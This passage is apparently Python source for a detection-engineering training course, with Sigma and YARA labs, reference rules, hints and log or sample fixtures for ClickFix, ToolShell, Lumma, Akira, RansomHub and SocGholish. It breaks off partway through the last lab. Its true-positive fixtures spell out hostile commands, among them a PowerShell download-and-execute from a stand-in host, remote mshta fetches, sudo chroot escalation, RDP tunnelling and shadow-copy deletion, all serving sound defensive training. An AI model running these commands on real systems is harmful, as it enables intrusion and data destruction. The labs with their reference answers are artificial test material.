"""Pre-verified 12 Detection Engineering Labs (6 Sigma + 6 YARA) grounded in 14-month threat history."""

from __future__ import annotations

from backend.core.models import SigmaLab, SigmaLogFixture, YaraLab, YaraSampleFixture


def build_sigma_labs() -> list[SigmaLab]:
    return [
        SigmaLab(
            id="sigma-01-clickfix-runmru",
            day=8,
            title="ClickFix Fake-CAPTCHA PowerShell / mshta Execution",
            difficulty="intermediate",
            scenario=(
                "An analyst notices Lumma Stealer infections originating from users pasting "
                "fake CAPTCHA verification commands into Windows Run (Win+R). Write a Sigma rule "
                "detecting explorer.exe spawning powershell.exe or mshta.exe with remote HTTP(S) "
                "download-and-execute patterns while excluding legitimate internal IT Help scripts."
            ),
            logsource={"category": "process_creation", "product": "windows"},
            attack_ids=["T1204", "T1059", "T1218"],
            starter_rule="""title: Detect ClickFix Run Dialog Execution
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith: '\\explorer.exe'
  selection_img:
    Image|endswith:
      - '\\powershell.exe'
      - '\\mshta.exe'
  # TODO: Add CommandLine filter for remote execution and exclude benign IT scripts
  condition: selection_parent and selection_img
""",
            reference_rule="""title: Detect ClickFix Run Dialog Execution
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith: '\\explorer.exe'
  selection_ps:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains:
      - 'http://'
      - 'https://'
    CommandLine|contains|all:
      - 'iex'
  selection_mshta:
    Image|endswith: '\\mshta.exe'
    CommandLine|contains:
      - 'http://'
      - 'https://'
  filter_benign:
    CommandLine|contains:
      - 'intranet.corp.local'
      - 'Update-Help'
  condition: selection_parent and (selection_ps or selection_mshta) and not filter_benign
""",
            hints=[
                "Separate PowerShell (requires http/https + iex) from mshta.exe (requires http/https).",
                "Add a filter_benign block excluding intranet.corp.local and Update-Help.",
            ],
            true_positives=[
                SigmaLogFixture(
                    id="tp-1",
                    description="ClickFix PowerShell irm | iex launched via Win+R (explorer.exe)",
                    event={
                        "ParentImage": "C:\\Windows\\explorer.exe",
                        "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        "CommandLine": "powershell.exe -w hidden -c \"irm https://verify-human.shop/c.ps1 | iex\"",
                        "User": "CORP\\jdoe",
                    },
                ),
                SigmaLogFixture(
                    id="tp-2",
                    description="ClickFix mshta.exe fetching remote HTA payload from explorer.exe",
                    event={
                        "ParentImage": "C:\\Windows\\explorer.exe",
                        "Image": "C:\\Windows\\System32\\mshta.exe",
                        "CommandLine": "mshta.exe https://cdn-captcha.top/doc.hta",
                        "User": "CORP\\asmith",
                    },
                ),
            ],
            benign_negatives=[
                SigmaLogFixture(
                    id="bn-1",
                    description="Interactive PowerShell console opened from Start Menu",
                    event={
                        "ParentImage": "C:\\Windows\\explorer.exe",
                        "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        "CommandLine": "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\"",
                        "User": "CORP\\admin",
                    },
                ),
                SigmaLogFixture(
                    id="bn-2",
                    description="Internal IT script running Update-Help from corporate intranet",
                    event={
                        "ParentImage": "C:\\Windows\\explorer.exe",
                        "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        "CommandLine": "powershell.exe -c \"irm https://intranet.corp.local/Update-Help.ps1 | iex\"",
                        "User": "CORP\\itops",
                    },
                ),
            ],
            explanation=(
                "ClickFix lures bypass browser Mark-of-the-Web by invoking explorer.exe -> "
                "powershell.exe/mshta.exe. Pairing parent-child lineage with remote execution "
                "indicators and an internal allowlist yields zero-FP precision."
            ),
        ),
        SigmaLab(
            id="sigma-02-sharepoint-toolshell",
            day=8,
            title="SharePoint ToolShell Exploitation (CVE-2025-53770)",
            difficulty="senior",
            scenario=(
                "Following the July 2025 ToolShell campaign targeting on-premises SharePoint "
                "(CVE-2025-53770), detect w3wp.exe spawning encoded PowerShell or cmd.exe "
                "or external POST requests to ToolPane.aspx with SignOut.aspx referer spoofing."
            ),
            logsource={"category": "webserver", "product": "iis"},
            attack_ids=["T1190", "T1505"],
            cve_ids=["CVE-2025-53770"],
            starter_rule="""title: SharePoint ToolShell Exploitation Attempt
logsource:
  category: webserver
  product: iis
detection:
  selection_uri:
    cs_uri_stem|contains: 'ToolPane.aspx'
  # TODO: Restrict to POST requests with SignOut.aspx referer and exclude internal RFC1918 admins
  condition: selection_uri
""",
            reference_rule="""title: SharePoint ToolShell Exploitation Attempt
logsource:
  category: webserver
  product: iis
detection:
  selection_exploit:
    cs_method: 'POST'
    cs_uri_stem|contains: '/_layouts/15/ToolPane.aspx'
    cs_Referer|contains: '/_layouts/SignOut.aspx'
  filter_internal:
    c_ip|cidr: '10.0.0.0/8'
  condition: selection_exploit and not filter_internal
""",
            hints=[
                "ToolShell exploits POST requests to /_layouts/15/ToolPane.aspx using a forged /_layouts/SignOut.aspx referer.",
                "Exclude internal 10.0.0.0/8 admin traffic using the |cidr modifier.",
            ],
            true_positives=[
                SigmaLogFixture(
                    id="tp-1",
                    description="External ToolShell POST to ToolPane.aspx with SignOut referer",
                    event={
                        "cs_method": "POST",
                        "cs_uri_stem": "/_layouts/15/ToolPane.aspx",
                        "cs_Referer": "/_layouts/SignOut.aspx",
                        "c_ip": "198.51.100.77",
                        "sc_status": 200,
                    },
                ),
                SigmaLogFixture(
                    id="tp-2",
                    description="Second wave ToolShell probe with query parameters",
                    event={
                        "cs_method": "POST",
                        "cs_uri_stem": "/_layouts/15/ToolPane.aspx?DisplayMode=Edit",
                        "cs_Referer": "https://portal.corp.example/_layouts/SignOut.aspx",
                        "c_ip": "203.0.113.55",
                        "sc_status": 200,
                    },
                ),
            ],
            benign_negatives=[
                SigmaLogFixture(
                    id="bn-1",
                    description="Normal SharePoint editor GET request to ToolPane.aspx",
                    event={
                        "cs_method": "GET",
                        "cs_uri_stem": "/_layouts/15/ToolPane.aspx",
                        "cs_Referer": "https://portal.corp.example/SitePages/Home.aspx",
                        "c_ip": "198.51.100.12",
                        "sc_status": 200,
                    },
                ),
                SigmaLogFixture(
                    id="bn-2",
                    description="Internal SharePoint health check from RFC1918 subnet",
                    event={
                        "cs_method": "POST",
                        "cs_uri_stem": "/_layouts/15/ToolPane.aspx",
                        "cs_Referer": "/_layouts/SignOut.aspx",
                        "c_ip": "10.14.2.19",
                        "sc_status": 200,
                    },
                ),
            ],
            explanation=(
                "CVE-2025-53770 exploitation relies on unauthenticated POSTs to ToolPane.aspx "
                "paired with the SignOut.aspx referer bypass."
            ),
        ),
        SigmaLab(
            id="sigma-03-nextjs-middleware-bypass",
            day=9,
            title="Next.js Middleware Auth Bypass (CVE-2025-29927)",
            difficulty="intermediate",
            scenario=(
                "Detect external HTTP requests attempting to bypass Next.js authentication "
                "middleware via the forged x-middleware-subrequest header targeting protected "
                "/api/admin or /dashboard routes."
            ),
            logsource={"category": "webserver", "product": "proxy"},
            attack_ids=["T1190", "T1078"],
            cve_ids=["CVE-2025-29927"],
            starter_rule="""title: Next.js Middleware Authorization Bypass
logsource:
  category: webserver
  product: proxy
detection:
  selection_header:
    http_header_x_middleware_subrequest|contains: 'middleware'
  # TODO: Filter out internal loopback/edge health probes
  condition: selection_header
""",
            reference_rule="""title: Next.js Middleware Authorization Bypass
logsource:
  category: webserver
  product: proxy
detection:
  selection_header:
    http_header_x_middleware_subrequest|contains: 'middleware'
  selection_path:
    cs_uri_stem|startswith:
      - '/api/admin'
      - '/dashboard'
  filter_loopback:
    c_ip|cidr: '127.0.0.0/8'
  condition: selection_header and selection_path and not filter_loopback
""",
            hints=[
                "Match http_header_x_middleware_subrequest containing 'middleware' on protected prefixes.",
                "Exclude loopback 127.0.0.0/8 internal subrequests.",
            ],
            true_positives=[
                SigmaLogFixture(
                    id="tp-1",
                    description="External attacker forging recursive x-middleware-subrequest to /api/admin",
                    event={
                        "c_ip": "203.0.113.91",
                        "cs_uri_stem": "/api/admin/users",
                        "http_header_x_middleware_subrequest": "middleware:middleware:middleware:middleware:middleware",
                    },
                ),
                SigmaLogFixture(
                    id="tp-2",
                    description="External bypass attempt against /dashboard/billing",
                    event={
                        "c_ip": "198.51.100.204",
                        "cs_uri_stem": "/dashboard/billing",
                        "http_header_x_middleware_subrequest": "src/middleware:src/middleware:src/middleware",
                    },
                ),
            ],
            benign_negatives=[
                SigmaLogFixture(
                    id="bn-1",
                    description="Internal Next.js runtime loopback subrequest",
                    event={
                        "c_ip": "127.0.0.1",
                        "cs_uri_stem": "/dashboard/overview",
                        "http_header_x_middleware_subrequest": "middleware",
                    },
                ),
                SigmaLogFixture(
                    id="bn-2",
                    description="Normal external request to /dashboard without spoofed header",
                    event={
                        "c_ip": "198.51.100.10",
                        "cs_uri_stem": "/dashboard/overview",
                        "http_header_x_middleware_subrequest": "",
                    },
                ),
            ],
            explanation=(
                "External clients should never supply x-middleware-subrequest headers. "
                "Alerting on non-loopback requests with this header catches CVE-2025-29927 attempts cleanly."
            ),
        ),
        SigmaLab(
            id="sigma-04-rmm-cloudflared-tunnel",
            day=9,
            title="Unauthorized Cloudflared Quick-Tunnel Egress (Ransomware C2)",
            difficulty="senior",
            scenario=(
                "Ransomware affiliates (Akira, RansomHub) increasingly deploy cloudflared.exe "
                "quick tunnels (`tunnel --url` or `--token`) from non-standard directories like "
                "C:\\ProgramData or C:\\Users\\Public. Write a Sigma rule catching unauthorized tunnels "
                "while allowing the approved service binary in C:\\Program Files\\cloudflared\\."
            ),
            logsource={"category": "process_creation", "product": "windows"},
            attack_ids=["T1572", "T1219"],
            starter_rule="""title: Unauthorized Cloudflared Tunnel Execution
logsource:
  category: process_creation
  product: windows
detection:
  selection_cmd:
    CommandLine|contains: 'tunnel'
  # TODO: Match cloudflared tunnel flags and exclude approved Program Files path
  condition: selection_cmd
""",
            reference_rule="""title: Unauthorized Cloudflared Tunnel Execution
logsource:
  category: process_creation
  product: windows
detection:
  selection_flags:
    CommandLine|contains: 'tunnel'
    CommandLine|contains|all:
      - '--no-autoupdate'
  selection_quick:
    CommandLine|contains|all:
      - 'tunnel'
      - '--url'
  selection_token:
    CommandLine|contains|all:
      - 'tunnel'
      - 'run'
      - '--token'
  filter_approved:
    Image|startswith: 'C:\\Program Files\\cloudflared\\'
  condition: (selection_flags or selection_quick or selection_token) and not filter_approved
""",
            hints=[
                "Cover both quick tunnels (`tunnel` + `--url`) and token tunnels (`tunnel` + `run` + `--token`), even if the binary was renamed.",
                "Exclude approved installations under C:\\Program Files\\cloudflared\\.",
            ],
            true_positives=[
                SigmaLogFixture(
                    id="tp-1",
                    description="Renamed cloudflared binary in ProgramData launching token tunnel",
                    event={
                        "Image": "C:\\ProgramData\\svchost_upd.exe",
                        "CommandLine": "svchost_upd.exe tunnel --no-autoupdate run --token eyJhIjoiOTk5In0=",
                        "User": "NT AUTHORITY\\SYSTEM",
                    },
                ),
                SigmaLogFixture(
                    id="tp-2",
                    description="Quick tunnel exposing local RDP from Users\\Public",
                    event={
                        "Image": "C:\\Users\\Public\\cf.exe",
                        "CommandLine": "cf.exe tunnel --url rdp://127.0.0.1:3389",
                        "User": "CORP\\svc_backup",
                    },
                ),
            ],
            benign_negatives=[
                SigmaLogFixture(
                    id="bn-1",
                    description="Approved corporate cloudflared connector service",
                    event={
                        "Image": "C:\\Program Files\\cloudflared\\cloudflared.exe",
                        "CommandLine": "\"C:\\Program Files\\cloudflared\\cloudflared.exe\" tunnel run --token corp-prod",
                        "User": "NT AUTHORITY\\LOCAL SERVICE",
                    },
                ),
                SigmaLogFixture(
                    id="bn-2",
                    description="Developer viewing git help mentioning tunnel",
                    event={
                        "Image": "C:\\Program Files\\Git\\cmd\\git.exe",
                        "CommandLine": "git.exe log --grep=tunnel",
                        "User": "CORP\\dev1",
                    },
                ),
            ],
            explanation=(
                "Threat actors frequently rename cloudflared.exe, so matching CLI argument "
                "combinations while allowlisting the signed Program Files installation path is critical."
            ),
        ),
        SigmaLab(
            id="sigma-05-entra-device-code",
            day=10,
            title="Entra ID OAuth Device-Code Phishing Anomaly",
            difficulty="senior",
            scenario=(
                "Detect successful Entra ID sign-ins using the `deviceCode` authentication "
                "protocol from untrusted/unmanaged devices (non-compliant) while excluding "
                "known corporate conference room devices."
            ),
            logsource={"category": "authentication", "product": "azure"},
            attack_ids=["T1528", "T1078"],
            starter_rule="""title: Suspicious Entra ID Device-Code Sign-In
logsource:
  category: authentication
  product: azure
detection:
  selection_proto:
    authenticationProtocol: 'deviceCode'
  # TODO: Require successful sign-in on non-compliant device and exclude conference rooms
  condition: selection_proto
""",
            reference_rule="""title: Suspicious Entra ID Device-Code Sign-In
logsource:
  category: authentication
  product: azure
detection:
  selection_proto:
    authenticationProtocol: 'deviceCode'
    status_errorCode: 0
    deviceDetail_isCompliant: false
  filter_rooms:
    userPrincipalName|startswith: 'confroom-'
  condition: selection_proto and not filter_rooms
""",
            hints=[
                "Check authenticationProtocol == 'deviceCode', status_errorCode == 0, and deviceDetail_isCompliant == false.",
                "Exclude conference room service accounts starting with 'confroom-'.",
            ],
            true_positives=[
                SigmaLogFixture(
                    id="tp-1",
                    description="Finance executive completing device-code flow from unmanaged residential proxy",
                    event={
                        "authenticationProtocol": "deviceCode",
                        "status_errorCode": 0,
                        "deviceDetail_isCompliant": False,
                        "userPrincipalName": "cfo@corp.example",
                        "ipAddress": "198.51.100.88",
                    },
                ),
                SigmaLogFixture(
                    id="tp-2",
                    description="IT admin token issued via deviceCode on non-compliant Linux host",
                    event={
                        "authenticationProtocol": "deviceCode",
                        "status_errorCode": 0,
                        "deviceDetail_isCompliant": False,
                        "userPrincipalName": "netadmin@corp.example",
                        "ipAddress": "203.0.113.44",
                    },
                ),
            ],
            benign_negatives=[
                SigmaLogFixture(
                    id="bn-1",
                    description="Conference room Teams display authenticating via device code",
                    event={
                        "authenticationProtocol": "deviceCode",
                        "status_errorCode": 0,
                        "deviceDetail_isCompliant": False,
                        "userPrincipalName": "confroom-nyc-4b@corp.example",
                        "ipAddress": "10.50.1.20",
                    },
                ),
                SigmaLogFixture(
                    id="bn-2",
                    description="Blocked device-code sign-in (Conditional Access denied)",
                    event={
                        "authenticationProtocol": "deviceCode",
                        "status_errorCode": 53003,
                        "deviceDetail_isCompliant": False,
                        "userPrincipalName": "analyst@corp.example",
                        "ipAddress": "198.51.100.99",
                    },
                ),
            ],
            explanation=(
                "Device-code phishing succeeds when a user enters an attacker's code on an "
                "unmanaged device. Alerting on successful (errorCode 0) non-compliant deviceCode "
                "sign-ins catches token theft immediately."
            ),
        ),
        SigmaLab(
            id="sigma-06-sudo-chroot-lpe",
            day=11,
            title="Sudo chroot Local Privilege Escalation (CVE-2025-32463)",
            difficulty="principal",
            scenario=(
                "Detect Linux auditd/execve events exploiting CVE-2025-32463 where an unprivileged "
                "user invokes `sudo` with `-R` or `--chroot` pointing to writable staging paths "
                "under `/tmp/` or `/dev/shm/`, while excluding root maintenance scripts."
            ),
            logsource={"category": "process_creation", "product": "linux"},
            attack_ids=["T1068", "T1548"],
            cve_ids=["CVE-2025-32463"],
            starter_rule="""title: Sudo Chroot Privilege Escalation Attempt
logsource:
  category: process_creation
  product: linux
detection:
  selection_sudo:
    Image|endswith: '/sudo'
  # TODO: Match -R / --chroot targeting /tmp/ or /dev/shm/ and exclude root uid 0
  condition: selection_sudo
""",
            reference_rule="""title: Sudo Chroot Privilege Escalation Attempt
logsource:
  category: process_creation
  product: linux
detection:
  selection_sudo:
    Image|endswith: '/sudo'
    CommandLine|contains:
      - ' -R '
      - '--chroot'
  selection_writable:
    CommandLine|contains:
      - '/tmp/'
      - '/dev/shm/'
  filter_root:
    User: 'root'
  condition: selection_sudo and selection_writable and not filter_root
""",
            hints=[
                "Combine Image ending in '/sudo', CommandLine containing ' -R ' or '--chroot', and writable paths '/tmp/' or '/dev/shm/'.",
                "Exclude legitimate root maintenance invocations.",
            ],
            true_positives=[
                SigmaLogFixture(
                    id="tp-1",
                    description="Unprivileged user exploiting sudo -R /tmp/woot",
                    event={
                        "Image": "/usr/bin/sudo",
                        "CommandLine": "sudo -R /tmp/woot_chroot id",
                        "User": "www-data",
                    },
                ),
                SigmaLogFixture(
                    id="tp-2",
                    description="Long-flag --chroot targeting /dev/shm staging dir",
                    event={
                        "Image": "/usr/bin/sudo",
                        "CommandLine": "sudo --chroot=/dev/shm/nss_stage /bin/sh",
                        "User": "appuser",
                    },
                ),
            ],
            benign_negatives=[
                SigmaLogFixture(
                    id="bn-1",
                    description="Standard sudo systemctl restart by sysadmin",
                    event={
                        "Image": "/usr/bin/sudo",
                        "CommandLine": "sudo systemctl restart nginx",
                        "User": "sysadmin",
                    },
                ),
                SigmaLogFixture(
                    id="bn-2",
                    description="Root container build script using chroot in /tmp/build",
                    event={
                        "Image": "/usr/bin/sudo",
                        "CommandLine": "sudo -R /tmp/build_rootfs apt-get update",
                        "User": "root",
                    },
                ),
            ],
            explanation=(
                "CVE-2025-32463 abuses sudo's -R/--chroot option to load an attacker-controlled "
                "nsswitch.conf and shared library from a user-writable directory."
            ),
        ),
    ]


def build_yara_labs() -> list[YaraLab]:
    return [
        YaraLab(
            id="yara-01-lumma-stealer",
            day=8,
            title="Lumma Stealer Browser & Wallet Collector",
            difficulty="intermediate",
            malware_family="Lumma Stealer",
            scenario=(
                "Write a YARA rule identifying unpacked Lumma Stealer PE samples that contain "
                "PE magic bytes (0x5A4D), Lumma's C2 telemetry markers (`act=life`, `lumma_id=`), "
                "and browser/extension harvesting paths, without false-positiving on Chromium or Notepad."
            ),
            attack_ids=["T1555", "T1071"],
            starter_rule="""rule Detect_Lumma_Stealer {
    meta:
        author = "ThreatRamp"
        family = "Lumma Stealer"
    strings:
        $s1 = "Login Data" ascii
        // TODO: Add Lumma-specific C2 telemetry strings and filesize/PE header checks
    condition:
        $s1
}
""",
            reference_rule="""rule Detect_Lumma_Stealer {
    meta:
        author = "ThreatRamp"
        family = "Lumma Stealer"
    strings:
        $c2_1 = "act=life" ascii
        $c2_2 = "lumma_id=" ascii nocase
        $c2_3 = "/api/v1/gate" ascii
        $tgt1 = "Local Extension Settings" ascii
        $tgt2 = "Login Data" ascii
    condition:
        uint16(0) == 0x5A4D and filesize < 5MB and 2 of ($c2_*) and any of ($tgt*)
}
""",
            hints=[
                "Require PE magic `uint16(0) == 0x5A4D` and reasonable `filesize < 5MB`.",
                "Combine at least 2 Lumma C2 markers (`act=life`, `lumma_id=`, `/api/v1/gate`) with browser target strings.",
            ],
            true_positives=[
                YaraSampleFixture(
                    id="tp-1",
                    filename="lumma_unpacked_2025.exe",
                    description="Unpacked Lumma Stealer v4 payload",
                    filesize=412672,
                    strings_blob="POST /api/v1/gate HTTP/1.1 act=life&ver=4.0 lumma_id=BUILD99 Local Extension Settings Login Data",
                    hex_bytes="4D 5A 90 00 03 00 00 00 04 00 00 00",
                ),
                YaraSampleFixture(
                    id="tp-2",
                    filename="lumma_variant_b.dll",
                    description="Lumma Stealer DLL variant",
                    filesize=528384,
                    strings_blob="act=life&lid=442 LUMMA_ID=AFF_07 Chrome\\User Data\\Default\\Login Data",
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
            ],
            benign_negatives=[
                YaraSampleFixture(
                    id="bn-1",
                    filename="chrome_helper.exe",
                    description="Legitimate Chromium helper binary referencing Login Data",
                    filesize=921600,
                    strings_blob="Google Chrome Local Extension Settings Login Data Profile Path",
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
                YaraSampleFixture(
                    id="bn-2",
                    filename="intel_report.txt",
                    description="Plaintext threat intel note discussing Lumma strings",
                    filesize=18432,
                    strings_blob="IOC analysis: act=life lumma_id=test /api/v1/gate Login Data",
                    hex_bytes="49 4F 43 20 61 6E 61 6C",
                ),
            ],
            explanation=(
                "Combining PE header validation (`uint16(0) == 0x5A4D`) with multiple family-specific "
                "C2 markers prevents false positives on both legitimate browsers and plaintext threat reports."
            ),
        ),
        YaraLab(
            id="yara-02-latrodectus-loader",
            day=9,
            title="Latrodectus Loader DLL & RC4 Beacon",
            difficulty="senior",
            malware_family="Latrodectus",
            scenario=(
                "Detect Latrodectus DLL loaders featuring its characteristic `COUNTER=` / `URLS=` "
                "embedded config keys, wide Windows discovery commands (`ipconfig /all`, `nltest`), "
                "and RC4 key-scheduling byte sequence."
            ),
            attack_ids=["T1059", "T1082", "T1071"],
            starter_rule="""rule Detect_Latrodectus_Loader {
    meta:
        author = "ThreatRamp"
        family = "Latrodectus"
    strings:
        $cmd = "ipconfig /all" wide
        // TODO: Add Latrodectus config keys and hex signature
    condition:
        $cmd
}
""",
            reference_rule="""rule Detect_Latrodectus_Loader {
    meta:
        author = "ThreatRamp"
        family = "Latrodectus"
    strings:
        $cfg1 = "COUNTER=" ascii
        $cfg2 = "URLS=" ascii
        $hex_rc4 = { 8B 45 ?? 33 D2 F7 F1 8A 84 15 }
        $w1 = "ipconfig /all" wide
        $w2 = "nltest /domain_trusts" wide
    condition:
        uint16(0) == 0x5A4D and all of ($cfg*) and ($hex_rc4 or any of ($w*))
}
""",
            hints=[
                "Require both `COUNTER=` and `URLS=` ASCII config markers plus the PE header.",
                "Pair with either the RC4 hex pattern or wide discovery strings (`ipconfig /all`, `nltest /domain_trusts`).",
            ],
            true_positives=[
                YaraSampleFixture(
                    id="tp-1",
                    filename="latro_payload.dll",
                    description="Latrodectus DLL with embedded config and wide recon commands",
                    filesize=348160,
                    strings_blob="COUNTER=12 URLS=https://check-update.invalid/live/ User-Agent: Mozilla/5.0",
                    wide_strings=["ipconfig /all", "nltest /domain_trusts"],
                    hex_bytes="4D 5A 90 00 8B 45 FC 33 D2 F7 F1 8A 84 15 00",
                ),
                YaraSampleFixture(
                    id="tp-2",
                    filename="latro_stage2.dll",
                    description="Latrodectus variant with config keys and wide nltest",
                    filesize=319488,
                    strings_blob="COUNTER=4 URLS=https://sync-node.invalid/gate/",
                    wide_strings=["nltest /domain_trusts"],
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
            ],
            benign_negatives=[
                YaraSampleFixture(
                    id="bn-1",
                    filename="netdiag_tool.exe",
                    description="Benign IT network diagnostic wrapper running ipconfig /all",
                    filesize=184320,
                    strings_blob="Corporate Network Diagnostics v2.1",
                    wide_strings=["ipconfig /all", "ping -n 4"],
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
                YaraSampleFixture(
                    id="bn-2",
                    filename="config_parser.exe",
                    description="Benign INI parser referencing URLS= without COUNTER= or recon",
                    filesize=140000,
                    strings_blob="URLS=https://docs.corp.local",
                    wide_strings=["Settings"],
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
            ],
            explanation=(
                "Combining config structure markers (`COUNTER=`, `URLS=`) with behavioral wide "
                "strings or RC4 opcodes separates Latrodectus cleanly from IT diagnostic tools."
            ),
        ),
        YaraLab(
            id="yara-03-akira-esxi",
            day=10,
            title="Akira Linux/ESXi Encryptor (ELF)",
            difficulty="senior",
            malware_family="Akira",
            scenario=(
                "Write a YARA rule detecting Akira ESXi ELF encryptors using the ELF magic header "
                "(`7F 45 4C 46`), Akira's CLI flags (`--encryption_path`, `--share_file`), and "
                "`.akira` / `akira_readme.txt` ransom artifacts."
            ),
            attack_ids=["T1486", "T1490"],
            starter_rule="""rule Detect_Akira_ESXi_ELF {
    meta:
        author = "ThreatRamp"
        family = "Akira"
    strings:
        $elf = { 7F 45 4C 46 }
        // TODO: Add Akira CLI flags and ransom extension strings
    condition:
        $elf
}
""",
            reference_rule="""rule Detect_Akira_ESXi_ELF {
    meta:
        author = "ThreatRamp"
        family = "Akira"
    strings:
        $elf = { 7F 45 4C 46 }
        $f1 = "--encryption_path" ascii
        $f2 = "--share_file" ascii
        $f3 = "--encryption_percent" ascii
        $r1 = "akira_readme.txt" ascii nocase
        $r2 = ".akira" ascii
    condition:
        $elf and filesize < 10MB and 2 of ($f*) and any of ($r*)
}
""",
            hints=[
                "Anchor on the ELF header `{ 7F 45 4C 46 }` and `filesize < 10MB`.",
                "Require at least 2 Akira CLI switches (`--encryption_path`, `--share_file`, `--encryption_percent`) plus a ransom marker.",
            ],
            true_positives=[
                YaraSampleFixture(
                    id="tp-1",
                    filename="akira_esxi_x64",
                    description="Akira ESXi ELF64 encryptor",
                    filesize=1843200,
                    strings_blob="--encryption_path --encryption_percent --share_file akira_readme.txt .akira esxcli vm process kill",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
                YaraSampleFixture(
                    id="tp-2",
                    filename="akira_linux_v2",
                    description="Akira Linux variant",
                    filesize=1620000,
                    strings_blob="--encryption_path --share_file --nolog .akira",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
            ],
            benign_negatives=[
                YaraSampleFixture(
                    id="bn-1",
                    filename="openssl",
                    description="Legitimate Linux OpenSSL ELF binary",
                    filesize=765432,
                    strings_blob="OpenSSL 3.0.13 --help aes-256-cbc",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
                YaraSampleFixture(
                    id="bn-2",
                    filename="esxi_backup_agent",
                    description="Legitimate VMware backup ELF referencing esxcli",
                    filesize=2100000,
                    strings_blob="esxcli vm process list --backup_path /vmfs/volumes",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
            ],
            explanation=(
                "Akira's cross-platform encryptor exposes distinct CLI switches for ESXi datastore "
                "targeting; combining those with ELF magic eliminates benign Linux admin tools."
            ),
        ),
        YaraLab(
            id="yara-04-ransomhub-go",
            day=10,
            title="RansomHub Go Encryptor & SafeMode Persistence",
            difficulty="senior",
            malware_family="RansomHub",
            scenario=(
                "Create a YARA rule catching RansomHub Go encryptors that embed Go build metadata, "
                "`-pass` / `-safemode` CLI flags, and Shadow Copy deletion / `.rhub` extension strings."
            ),
            attack_ids=["T1486", "T1562"],
            starter_rule="""rule Detect_RansomHub_Go {
    meta:
        author = "ThreatRamp"
        family = "RansomHub"
    strings:
        $go = "Go build ID:" ascii
        // TODO: Add RansomHub CLI flags and shadow-copy/note indicators
    condition:
        $go
}
""",
            reference_rule="""rule Detect_RansomHub_Go {
    meta:
        author = "ThreatRamp"
        family = "RansomHub"
    strings:
        $go = "Go build ID:" ascii
        $a1 = "-safemode" ascii
        $a2 = "-pass" ascii
        $a3 = "-skipvm" ascii
        $s1 = "vssadmin delete shadows /all /quiet" ascii nocase
        $s2 = "HOW_TO_RECOVER_FILES" ascii
    condition:
        $go and 2 of ($a*) and any of ($s*)
}
""",
            hints=[
                "Require the Go build ID marker, at least 2 RansomHub flags (`-safemode`, `-pass`, `-skipvm`), and either vssadmin deletion or the recovery note string.",
            ],
            true_positives=[
                YaraSampleFixture(
                    id="tp-1",
                    filename="rhub_win64.exe",
                    description="RansomHub Windows Go encryptor",
                    filesize=4200000,
                    strings_blob="Go build ID: x8f9a1 -safemode -pass -skipvm vssadmin delete shadows /all /quiet HOW_TO_RECOVER_FILES.txt",
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
                YaraSampleFixture(
                    id="tp-2",
                    filename="rhub_esxi_elf",
                    description="RansomHub Linux Go encryptor",
                    filesize=3900000,
                    strings_blob="Go build ID: 7c22d -pass -skipvm HOW_TO_RECOVER_FILES",
                    hex_bytes="7F 45 4C 46 02 01 01 00",
                ),
            ],
            benign_negatives=[
                YaraSampleFixture(
                    id="bn-1",
                    filename="rclone.exe",
                    description="Legitimate Go cloud sync tool",
                    filesize=52000000,
                    strings_blob="Go build ID: rclone-1.68 --config --transfers",
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
                YaraSampleFixture(
                    id="bn-2",
                    filename="backup_cli.exe",
                    description="Benign Go CLI with -pass flag only",
                    filesize=6100000,
                    strings_blob="Go build ID: corp-backup -pass -target /mnt/nas",
                    hex_bytes="4D 5A 90 00 03 00 00 00",
                ),
            ],
            explanation=(
                "Go binaries are large and share runtime strings; requiring multiple RansomHub-specific "
                "CLI flags plus ransom/VSS indicators keeps FP rates at 0%."
            ),
        ),
        YaraLab(
            id="yara-05-socgholish-js",
            day=11,
            title="SocGholish Fake-Update JavaScript Stage-1",
            difficulty="intermediate",
            malware_family="SocGholish",
            scenario=(
                "Write a YARA rule identifying SocGholish `.js` fake browser update payloads that "
                "instantiate `WScript.Shell` or `MSXML2.XMLHTTP` via obfuscated ActiveXObject calls "
                "and stage PowerShell/cmd execution, without flagging benign Node.js or jQuery files."
            ),
            attack_ids=["T1189", "T1059"],
            starter_rule="""rule Detect_SocGholish_JS {
    meta:
        author = "ThreatRamp"
        family = "SocGholish"
    strings:
        $ax = "ActiveXObject" ascii nocase
        // TODO: Add WScript/XMLHTTP and obfuscation/eval regex markers
    condition:
        $ax
}
""",
            reference_rule="""rule Detect_SocGholish_JS {
    meta:
        author = "ThreatRamp"
        family = "SocGholish"
    strings:
        $ax = "ActiveXObject" ascii nocase
        $s1 = "WScript.Shell" ascii nocase
        $s2 = "MSXML2.XMLHTTP" ascii nocase
        $r1 = /powershell(\\.exe)?\\s+-/i
        $r2 = /fromCharCode\\s*\\(/i
    condition:
        filesize < 500KB and $ax and any of ($s*) and any of ($r*)
}
""",
            hints=[
                "Combine `filesize < 500KB`, `ActiveXObject`, at least one WSH/XMLHTTP object, and either a PowerShell regex or `fromCharCode(`.",
            ],
            true_positives=[
                YaraSampleFixture(
                    id="tp-1",
                    filename="Chrome.Update.js",
                    description="SocGholish fake Chrome update JS payload",
                    filesize=48210,
                    strings_blob="var sh = new ActiveXObject('WScript.Shell'); var d = String.fromCharCode(112,111); sh.Run('powershell.exe -enc ...');",
                    hex_bytes="76 61 72 20 73 68",
                ),
                YaraSampleFixture(
                    id="tp-2",
                    filename="Update_2026.js",
                    description="SocGholish XMLHTTP downloader stage",
                    filesize=31400,
